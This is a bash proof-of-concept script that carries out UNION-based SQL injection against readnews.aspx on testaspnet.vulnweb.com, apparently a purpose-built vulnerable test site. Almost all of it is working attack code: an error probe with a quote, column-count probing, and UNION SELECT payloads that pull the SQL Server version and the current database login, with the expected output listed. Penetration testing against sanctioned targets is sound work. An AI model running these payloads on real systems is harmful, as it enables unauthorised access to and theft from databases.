#!/bin/bash
# PoC: UNION-based SQL injection in readnews.aspx?id (testaspnet.vulnweb.com)
# Proves: attacker-controlled SQL reaches the database and can read arbitrary data.
# Usage: ./poc_sqli_readnews.sh
U="http://testaspnet.vulnweb.com/readnews.aspx"

echo "[1] Baseline: id=1 -> normal page"
curl -s -o /dev/null -w "    code=%{http_code} size=%{size_download}\n" "$U?id=1"

echo "[2] Error probe: id=1' -> application swallows SQL error, body empty"
curl -s -o /dev/null -w "    code=%{http_code} size=%{size_download}\n" "$U?id=1%27"

echo "[3] UNION column count: 4 columns accepted (non-zero body)"
for n in 3 4 5; do
  cols=$(python3 -c "print(','.join(['NULL']*$n))")
  s=$(curl -s -o /dev/null -w '%{size_download}' -G --data-urlencode "id=1 UNION SELECT $cols" "$U")
  echo "    columns=$n size=$s"
done

echo "[4] Data extraction: version banner + current user via UNION"
PAYLOAD="1 UNION SELECT NULL,NULL,@@VERSION,NULL"
echo "    payload: $PAYLOAD"
curl -s -G --data-urlencode "id=$PAYLOAD" "$U" \
  | tr -d '\r' \
  | grep -oE 'Microsoft SQL Server[^<]{0,80}|SQL Server [0-9.]+' | head -3

PAYLOAD2="1 UNION SELECT NULL,NULL,SUSER_SNAME(),NULL"
echo "    payload: $PAYLOAD2"
curl -s -G --data-urlencode "id=$PAYLOAD2" "$U" \
  | tr -d '\r' \
  | sed -n 's/.*<td[^>]*>\([a-zA-Z0-9_\\-]*\)<\/td>.*/\1/p' | head -5

echo
echo "Expected: steps 1 gives ~13504 bytes, 2 gives 0 bytes (error),"
echo "3 shows only columns=4 returns a body, 4 prints DB version/principal."
